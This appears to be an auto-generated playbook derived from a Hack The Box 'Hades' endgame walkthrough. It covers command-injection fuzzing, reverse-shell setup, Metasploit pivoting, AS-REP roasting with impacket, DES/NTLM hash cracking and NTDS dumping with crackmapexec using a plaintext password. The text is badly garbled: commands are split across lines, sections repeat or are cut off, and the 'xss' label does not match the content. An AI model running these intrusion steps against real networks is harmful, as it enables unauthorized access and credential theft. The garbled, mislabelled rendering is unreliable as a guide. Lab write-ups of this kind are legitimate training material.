# 1/35

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-46464116C720BD8E`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/endgames/Retired/Hades.pdf
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/endgames/Retired/Hades.pdf
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** CTF 11
**Difficulty:** 

## Description

================== Since this is an environment I need to move through I am going to use Metasploit

## Concept

================== Since this is an environment I need to move through I am going to use Metasploit

## Objective

Reproduce the documented solution for 1/35 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- | HADES {target_ip} |
- C = US
- 1691 = SSL value returned for {target_ip}
- 4/35

## Tools

nmap, ffuf, nikto, burpsuite, curl, wget, netcat, python, file, tshark, tcpdump, hashcat, john, openssl, docker, smbclient

## Phases

### analysis: | HADES {target_ip} |

================== Since this is an environment I need to move through I am going to use Metasploit

```bash
msfconsole
workspace -a Hades
workspace Hades
use auxiliary
/
scanner
/
portscan
/
tcp
set
-g RHOSTS {target_ip}
set
-g LHOST {target_ip}
run
```

**Expected:** db_nmap -sC -sV -O -A {target_ip}

### analysis: C = US

The SSL Checker on the site shows this info as well METASPLOIT MODULE RESULTS More to help my familiarity with Metasploit

```bash
openssl s_client -connect {target_ip}
:
443
```

**Expected:** use auxiliary
/
scanner
/
http
/
ssl
# REUSLTS
{target_ip}
:
443 - Subject
:
/
C=US
/
ST=New York
/
L=New York City
/
O=Gigantic Hosting Limited
/
OU=IT
/
CN={target_ip}
/
emailAddress=it@gigantichosting.com
[*] {target_ip}
:
443 - Issuer
:
/
C=US
/
ST=New York
/
L=New York City
/
O=Gigantic Hosting Limited
/
OU=IT
/
CN={target_ip}
/
emailAddress=it@gigantichosting.com
[*] {target_ip}
:
443 - Signature Alg
:
sha256WithRSAEncryption
[*] {target_ip}
:
443 - Public Key Size
:
2048 bits
[*] {target_ip}
:
443 - Not Valid Before
:
2019-09-04 21
:
52
:
00 UTC
[*] {target_ip}
:
443 - Not Valid After
:
2039-08-30 21
:
52
:
00 UTC
[+] {target_ip}
:
443 - Certificate contains no CA Issuers extension... possible self signed
certificate
[+] {target_ip}
:
443 - Certificate Subject and Issuer match... possible self signed certificate
[*] {target_ip}
:
443 - Has common name {target_ip}
[*] {target_ip}
:
443 - Scanned 1 of 1 hosts
(
100%
complete)
...
use auxiliary
/
scanner
/
http
/
title
# RESULTS
[{target_ip}
:
443] [C
:
200] [R
:
] [S
:
Apache
/
2.4.29
(
Ubuntu
)
] Gigantic Hosting
|
Home
...
ues auxiliary
/
scanner
/
http
/
http_version
# RESULTS
{target_ip}
:
443 Apache
/
2.4.29
(
Ubuntu
)
..

### analysis: 1691 = SSL value returned for {target_ip}

Wordlist Resource RESOURCE: https://github.com/fuzzdb-project/fuzzdb During my Fuzz results from above I found a few values that were intriguing. This method proved to not work for this machine. The machine is not stable and fuzzing caused issues The values 127.1, 0, */*, and {target_ip} all returned the same results The below request value caused a 404 error name=0'||UTL_HTTP.REQUEST The below request returned a value I have not seen the response of as the web application stopped working correc

**Expected:** # This is the format for finding the injection. Jist a matter of finding the wordlist as I have not been
able to make educated or blind successful guesses
ffuf -X
"POST"
-w
/
usr
/
share
/
fuzzdb
/
attack
/
os-cmd-execution
/
Commands-Linux.txt -u https
://
{target_ip}
/
ssltools
/
certificate.php -H
'Host: {target_ip}'
-H
'Accept: text/html,application/xhtml+xml,application/
xml;q=0.9,*/*;q=0.8'
-H
'Content-Length: 16'
-H
'Referer: https://{target_ip}/services.html'
-H
'Content-
Type: application/x-www-form-urlencoded'
-d
"name=0FUZZ"
-c -r -fs 1066,1491,1691

### analysis: 4/35

name=0@* [Status: 200, Size: 1731, Words: 201, Lines: 89] I was not getting any results returned which of course most likely means there is some filtering going on. This means guess and check. I was able to find certain characters were eliminated by adding them after the name parmater. If a character was not removed it would still exist. For example... name={target_ip}; Returns the same results as if it was just {target_ip} name={target_ip} would not return a result After gaining a reverse shell

**Expected:** # Start Apache web server on attack machine
systemctl start apache2
systemctl status apache2
...
# Start tcpdump to watch for the packet communication
tcpdump -i tun0

### analysis: {target_ip} is the nameserver in /etc/resolv.conf

There was once an established connection from {target_ip}:50594 We are going to want to use this machine as a pivot to find other machines. We first need to create a route so all traffic destined for the {target_ip}/24 (I did /16 just in case) network are sent through the session.

**Expected:** # Background your meterpreter session if you havent already
background
...
# Add the route to the target slocal subnet
route add {target_ip} {target_ip} 5
route add {target_ip} {target_ip} 5
route add 192.168.3 {target_ip} 5
...
# If you dont know anything about networking you can alos use metasploits autoroute module
use multi
/
manage
/
autoroute
set
SESSION 5
set
NETMASK {target_ip}
# or of course {target_ip}
...
# Perform a ping sweep
use auxiliary
/
scanner
/
portscan
/
tcp
set
RHOSTS {target_ip}
/
24
set
PORTS 22,53,80,389,443,445,636
# I set the above ports because 22 makes me thinkg Linux, 53 finds DNS server, 389 and 636 find LDAP
server, 80 and 443 are web servers, 445 is a file server. Seems like a good starting point

### analysis: PORT STATE SERVICE

80/tcp open http 443/tcp open https 445/tcp open microsoft-ds 5985/tcp open wsman The dnshostname appears to be dnsHostName: dc1.htb.local. THis was thanks to an nmap enum script. ldap-rootdse.nse And so the runnig of the enum scripts began. I ran a brute force to obtain a user hash for.

**Expected:** proxychains nmap --script=ldap-rootdse.nse {target_ip} -Pn -p 389 -sT
...
proxychains python
/
opt
/
ActiveDirectory
/
impacket
/
examples
/
GetNPUsers.py HTB
/
-usersfile
/
usr
/
share
/
SecLists
/
Usernames
/
xato-net-10-million-usernames-dup.txt -format hashcat -dc-ip {target_ip}

### analysis: DC1 SMB

The Users share looked interesting so I accessed that over SMB and obtained the second flag thanks Bob!

**Expected:** ProxyChains-3.1
(
http
://
proxychains.sf.net
)
...
Sharename Type Comment
--------- ---- -------
ADMIN$ Disk Remote Admin
C$ Disk Default share
IPC$ IPC Remote IPC
NETLOGON Disk Logon server share
SYSVOL Disk Logon server share
Users Disk
SMB1 disabled -- no workgroup available

### analysis: CONTENTS OF HASHES.TXT

Execute hashcat command Finally crack the last 4 characters I used the hash to enum the DEV machine a little more Next I created a couple Skeleton tickets using the hash I converted

**Expected:** DC957B6B58E0E326
:
68e44169f9a095f8
019B3B201DD3FED2
:
68e44169f9a095f8
...
# Issue the below command to crack the hashes. I run Kali so the location of my DES charsets are in /usr/
share/hashcat
hashcat -m 14000 -a 3 -1
/
usr
/
share
/
hashcat
/
charsets
/
DES_full.charset --hex-charset hashes.txt
68e44169f9a095f8 --force
...
# If you computer cant handle cracking the hash use crack.sh
...
/
usr
/
lib
/
hashcat-utils
/
ct3_to_ntlm.bin 45B22014E8831FF5 2cec4d8ec94d099d
# RESULTS
de22
...
proxychains crackmapexec {target_ip} -u
'bob'
-p
'Passw0rd1!'
--ntds vss
# RESULTS
{target_ip}
:
445 DEV [*] Windows 10.0 Build 17763
(
name
:
DEV
)
(
domain
:
HTB
)

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/endgames/Retired/Hades.pdf`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/endgames/Retired/Hades.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
